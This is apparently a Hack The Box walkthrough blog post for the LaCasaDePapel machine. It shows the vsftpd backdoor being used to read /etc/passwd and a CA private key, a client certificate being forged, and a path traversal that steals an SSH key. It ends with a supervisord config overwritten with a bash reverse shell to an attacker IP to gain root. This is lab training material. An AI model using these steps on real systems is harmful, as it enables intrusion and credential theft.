---
title: "Hackthebox LaCasaDePapel Walkthrough"
description: "Hackthebox LaCasaDePapel Walkthrough"
date: 2026-12-23 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,LaCasaDePapel,Walkthrough,Linux]
image :
    path : /assets/img/lacasadepapel/banner.png
---

- LaCasaDePapel is a Linux Medium Level Machine . i trigger the old vsftpd 2.3.4 backdoor to land in a psysh php console as dali , read the certificate authority key , forge a client certificate to pass the mutual TLS check on the https app , download professor's ssh key through its file browser , and finally overwrite a supervisord config that root re-reads to execute my command .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan . the box runs vsftpd 2.3.4 , an Express node app on 80 , and an https app on 443 that demands a client certificate ( mutual TLS ) .

```
PORT     STATE SERVICE  VERSION
21/tcp   open  ftp      vsftpd 2.3.4
22/tcp   open  ssh      OpenSSH 7.9
80/tcp   open  http     Node.js (Express middleware)
443/tcp  open  ssl/http Node.js Express framework
```

![](/assets/img/lacasadepapel/20251007032138.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- vsftpd 2.3.4 carries the famous smiley backdoor ( CVE-2011-2523 ) . triggering it lands me in a psysh php console running as dali , where i can call php functions directly .

![](/assets/img/lacasadepapel/20251007035647.png)

```
$ echo file_get_contents("/etc/passwd")
dali:x:1000:1000:dali,,,:/home/dali:/usr/bin/psysh
```

- the mutual TLS on 443 means i need a client certificate signed by the server's CA . from the psysh console i read nairobi's ca.key .

```
$ echo file_get_contents("/home/nairobi/ca.key")
-----BEGIN PRIVATE KEY-----
...
```

- i exported the server certificate , confirmed it matched the CA public key , then generated and signed my own client certificate and imported it into the browser .

```
openssl genrsa -out client.key 4096
openssl req -new -key client.key -out client.req
openssl x509 -req -in client.req -CA lacasadepapel.crt -CAkey ca.key -set_serial 101 -days 365 -out client.cer
openssl pkcs12 -export -inkey client.key -in client.cer -out client.p12
```

- with the certificate accepted , the https app is a file browser that serves season files by base64 path . i abused it to read professor's private ssh key .

```
┌──(kali)-[~]
└─$ echo -n ../.ssh/id_rsa | base64
https://10.129.93.40/file/Li4vLnNzaC9pZF9yc2E=
```

```
┌──(kali)-[~/Downloads]
└─$ ssh -i id_rsa professor@10.129.93.40
lacasadepapel [~]$
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- in professor's home there is memcached.ini , a supervisord program config . supervisord runs as root and re-reads these files , so i replaced the config with a command that spawns a reverse shell .

```
lacasadepapel [~]$ cat memcached.ini
[program:memcached]
command = sudo -u nobody /usr/bin/node /home/professor/memcached.js
```

```
[program:memcached]
command = bash -c "bash -i >& /dev/tcp/10.10.15.43/9001 0>&1"
```

- when supervisord picked up the change it ran my command as root .

```
$ nc -nvlp 9001
bash-4.4# whoami
root
bash-4.4# cat /root/root.txt
bash-4.4# cat /home/berlin/user.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
